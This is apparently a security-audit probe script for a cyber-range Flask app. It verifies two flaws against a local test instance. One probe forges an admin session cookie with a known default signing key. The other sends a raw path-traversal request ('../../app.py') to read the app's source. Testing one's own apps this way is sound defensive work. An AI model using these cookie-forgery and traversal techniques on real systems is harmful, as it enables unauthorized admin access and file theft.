import importlib.util
import json
import os
import socket
import sys
import tempfile
import threading
import time

ORIG = sys.argv[1]


def fresh_original(set_secret):
    os.environ.pop("SECRET_KEY", None)
    if set_secret:
        os.environ["SECRET_KEY"] = set_secret
    tmp = tempfile.mkdtemp(prefix="cr_probe_")
    os.makedirs(os.path.join(tmp, "uploads"), exist_ok=True)
    spec = importlib.util.spec_from_file_location("cr_probe_app", os.path.join(ORIG, "app.py"))
    m = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = m
    spec.loader.exec_module(m)
    m.app.config.update(TESTING=True,
                        DATABASE=os.path.join(tmp, "db.sqlite"),
                        UPLOAD_FOLDER=os.path.join(tmp, "uploads"))
    with m.app.app_context():
        m.setup()
    return m, tmp


def probe_p2_01():
    KNOWN = "cyberrange-dev-secret-change-me"
    m, _ = fresh_original(set_secret=None)
    used_default = (m.app.config["SECRET_KEY"] == KNOWN)
    serializer = m.app.session_interface.get_signing_serializer(m.app)
    forged = serializer.dumps({"user_id": 1})
    c = m.app.test_client()
    c.set_cookie("session", forged)
    r = c.get("/manage")
    reached = r.status_code == 200
    return {
        "id": "P2-01", "title": "Predictable Flask session signing key",
        "present": bool(used_default and reached),
        "request": "forge cookie serializer.dumps({'user_id':1}) with key "
                   "'cyberrange-dev-secret-change-me'; GET /manage (never logged in)",
        "observed": f"app default key == known fallback: {used_default}; "
                    f"/manage with forged cookie → HTTP {r.status_code}",
        "note": "No credentials used. A public key lets anyone mint an admin session.",
    }


def probe_p3_04():
    m, _ = fresh_original(set_secret="probe-secret-key-0123456789-abcdefghij")
    c = m.app.test_client()
    c.post("/login", data={"identity": "maya", "password": "MayaPass!2026"})
    cookie = None
    for ck in c._cookies.values() if hasattr(c, "_cookies") else []:
        pass
    sess = None
    try:
        sess = c.get_cookie("session").value
    except Exception:
        r = c.post("/login", data={"identity": "maya", "password": "MayaPass!2026"})
        sc = r.headers.get("Set-Cookie", "")
        if "session=" in sc:
            sess = sc.split("session=", 1)[1].split(";", 1)[0]
    from werkzeug.serving import make_server
    srv = make_server("127.0.0.1", 5099, m.app, threaded=True)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    time.sleep(0.6)
    try:
        raw = (
            "GET /challenge-file/../../app.py HTTP/1.1\r\n"
            "Host: 127.0.0.1:5099\r\n"
            f"Cookie: session={sess}\r\n"
            "Connection: close\r\n\r\n"
        )
        s = socket.create_connection(("127.0.0.1", 5099), timeout=5)
        s.sendall(raw.encode())
        buf = b""
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            buf += chunk
        s.close()
    finally:
        srv.shutdown()
    status_line = buf.split(b"\r\n", 1)[0].decode("latin1")
    got_source = b"Flask(__name__)" in buf
    return {
        "id": "P3-04", "title": "Path traversal arbitrary file read (download)",
        "present": bool(got_source),
        "request": "raw: GET /challenge-file/../../app.py  (segments NOT normalized by client)",
        "observed": f"{status_line}; body contains app.py source: {got_source}",
        "note": "A raw client that preserves '../' reads files outside the uploads dir.",
    }


if __name__ == "__main__":
    out = {"results": [probe_p2_01(), probe_p3_04()]}
    with open(sys.argv[2], "w") as f:
        json.dump(out, f, indent=2)
    for r in out["results"]:
        print(f"{r['id']}={r['present']} :: {r['observed']}")
